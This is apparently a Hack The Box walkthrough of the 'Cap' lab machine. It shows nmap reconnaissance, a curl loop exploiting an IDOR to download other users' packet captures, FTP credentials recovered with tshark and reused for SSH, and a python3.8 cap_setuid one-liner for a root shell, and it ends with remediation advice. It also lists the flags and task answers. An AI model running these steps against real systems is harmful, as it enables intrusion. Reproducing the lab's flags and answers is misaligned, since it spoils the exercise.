# Hack The Box — Cap

![Platform](https://img.shields.io/badge/platform-HackTheBox-9ECE6A)
![OS](https://img.shields.io/badge/OS-Linux-blue)
![Difficulty](https://img.shields.io/badge/difficulty-Easy-brightgreen)

> **Target:** `10.129.252.200`
> **OS:** Linux (Ubuntu 20.04)
> **Difficulty:** Easy
> **Attack path:** IDOR on a PCAP dashboard → cleartext FTP creds in a packet capture → SSH foothold → `cap_setuid` capability on `python3.8` → root

---

## Summary

`Cap` hosts a Flask ("Security Dashboard") web app on port 80 that runs 5‑second `tcpdump`
captures and stores each one at `/data/<id>`. The `<id>` is a simple incrementing integer with
**no authorization check (IDOR)**, so any user can download another user's capture. One stored
capture (`id = 0`) contains **cleartext FTP credentials** for the user `nathan`. The same password
works over **SSH**, giving a foothold. Privilege escalation is a classic Linux **capabilities**
abuse: `/usr/bin/python3.8` carries `cap_setuid`, which lets us call `os.setuid(0)` and spawn a
root shell.

---

## 1. Reconnaissance

### Nmap

```bash
nmap -p- --min-rate 2000 -T4 -Pn 10.129.252.200
nmap -sC -sV -p21,22,80 10.129.252.200
```

![nmap](images/t1_nmap.png)

| Port | Service | Version |
|------|---------|---------|
| 21/tcp | FTP | vsftpd 3.0.3 |
| 22/tcp | SSH | OpenSSH 8.2p1 (Ubuntu) |
| 80/tcp | HTTP | Gunicorn — *Security Dashboard* |

**Open TCP ports: 3.** FTP does not allow anonymous login, so the web app is the way in.

### Web app

The dashboard exposes four actions:

- `/` – Dashboard
- `/capture` – *Security Snapshot (5 Second PCAP + Analysis)*
- `/ip` – `ifconfig` output
- `/netstat` – `netstat` output

![dashboard](images/dashboard.png)

Requesting `/capture` runs a packet capture and **redirects to `/data/<id>`**, where `<id>` is the
scan's id number. The result page shows packet statistics and a **Download** button for the raw
`.pcap`.

![data0](images/data0.png)

---

## 2. IDOR — reading other users' captures

`/capture` → `302 Found` → `/data/<id>`. The id is a small, predictable integer and there is **no
session or ownership check**, so we can walk the ids and download captures that belong to other
users directly from `/download/<id>`:

```bash
for id in 0 1 2 3; do
  echo "id=$id $(curl -s -o /dev/null -w '%{http_code}' http://10.129.252.200/download/$id)"
done
curl -s http://10.129.252.200/download/0 -o 0.pcap
```

![idor](images/t2_idor.png)

Capture **`id = 0`** was generated before ours and belongs to another session.

---

## 3. Cleartext credentials in the PCAP

FTP is a plaintext protocol, so the captured session leaks the login in the clear. Filtering the
capture for FTP reveals the credentials:

```bash
tshark -r 0.pcap -Y ftp
```

![creds](images/t3_creds.png)

```
user : nathan
pass : Buck3tH4TF0RM3!
```

> The **sensitive data lives in the `FTP` application‑layer protocol**, inside PCAP **`id 0`**.

---

## 4. Foothold — SSH as nathan

The recovered FTP password is reused on **SSH**:

```bash
ssh nathan@10.129.252.200      # Buck3tH4TF0RM3!
```

![user](images/t4_user.png)

```
user.txt : fb10c31a33a419b35e438331bf3261f6
```

---

## 5. Privilege Escalation — `cap_setuid` on python3.8

Enumerating file capabilities shows the Python interpreter has been granted `cap_setuid`:

```bash
getcap -r / 2>/dev/null
# /usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
```

`cap_setuid` lets the process change its UID to 0 without being setuid‑root. We abuse it directly:

```bash
/usr/bin/python3.8 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

![root](images/t5_root.png)

```
root.txt : d49dceefec24006e0e60f18e2b4c0aec
```

> Full path of the abusable binary: **`/usr/bin/python3.8`**

---

## Flags

| Flag | Value |
|------|-------|
| user.txt | `fb10c31a33a419b35e438331bf3261f6` |
| root.txt | `d49dceefec24006e0e60f18e2b4c0aec` |

---

## Task answers

| # | Question | Answer |
|---|----------|--------|
| 1 | How many TCP ports are open? | **3** |
| 2 | `/capture` redirects to `/[something]/[id]` — what is `[something]`? | **data** |
| 3 | Can you get to other users' scans? | **Yes** (IDOR, no auth) |
| 4 | ID of the PCAP that contains sensitive data | **0** |
| 5 | Application‑layer protocol holding the sensitive data | **FTP** |
| 6 | Other service nathan's FTP password works on | **SSH** |
| 7 | Full path to the binary with special capabilities | **`/usr/bin/python3.8`** |

---

## Remediation

- **Authorization:** tie each capture to its owner's session and verify ownership on
  `/data/<id>` and `/download/<id>`; use unguessable identifiers (UUIDs) instead of sequential ids.
- **No plaintext protocols:** replace FTP with SFTP/FTPS so credentials can't be sniffed.
- **Credential hygiene:** don't reuse the same password across FTP and SSH.
- **Least privilege:** remove `cap_setuid` from `/usr/bin/python3.8`
  (`setcap -r /usr/bin/python3.8`); grant capabilities only to purpose‑built helper binaries.

---

<sub>For authorized Hack The Box lab use / educational purposes only.</sub>
